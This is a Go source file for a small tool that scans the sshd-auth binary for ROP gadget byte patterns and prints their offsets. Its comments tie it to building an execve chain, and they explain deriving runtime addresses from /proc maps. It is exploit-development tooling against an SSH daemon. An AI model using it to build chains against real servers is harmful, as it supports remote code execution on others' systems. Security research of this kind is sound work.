// Command gadget scans sshd-auth for the small ROP gadgets a one-gadget execve
// chain needs, and reports file offsets. sshd-auth is PIE, so the runtime address
// is the load base plus the offset printed here; the base comes from
// /proc/<sshd-auth pid>/maps through the admin console.
package main

import (
	"encoding/hex"
	"flag"
	"fmt"
	"os"
	"strings"
)

var (
	path  = flag.String("bin", "tmp/sshd-auth", "binary to scan")
	pats  = flag.String("pat", "5fc3,5ec3,5ac3,59c3,58c3,5dc3,415ec3,415fc3,c3", "comma list of hex gadget byte patterns")
	limit = flag.Int("limit", 12, "max offsets printed per pattern")
)

func main() {
	flag.Parse()
	data, err := os.ReadFile(*path)
	if err != nil {
		fmt.Println("gadget:", err)
		return
	}
	for _, p := range strings.Split(*pats, ",") {
		p = strings.TrimSpace(p)
		if p == "" {
			continue
		}
		needle, err := hex.DecodeString(p)
		if err != nil {
			fmt.Printf("%s: bad hex: %v\n", p, err)
			continue
		}
		hits := []string{}
		for off := 0; off+len(needle) <= len(data); {
			i := indexFrom(data, needle, off)
			if i < 0 {
				break
			}
			hits = append(hits, fmt.Sprintf("0x%x", i))
			off = i + 1
			if len(hits) >= *limit {
				break
			}
		}
		fmt.Printf("%-8s %d hit(s): %s\n", p, len(hits), strings.Join(hits, " "))
	}
}

func indexFrom(hay, needle []byte, from int) int {
	for i := from; i+len(needle) <= len(hay); i++ {
		ok := true
		for j := range needle {
			if hay[i+j] != needle[j] {
				ok = false
				break
			}
		}
		if ok {
			return i
		}
	}
	return -1
}
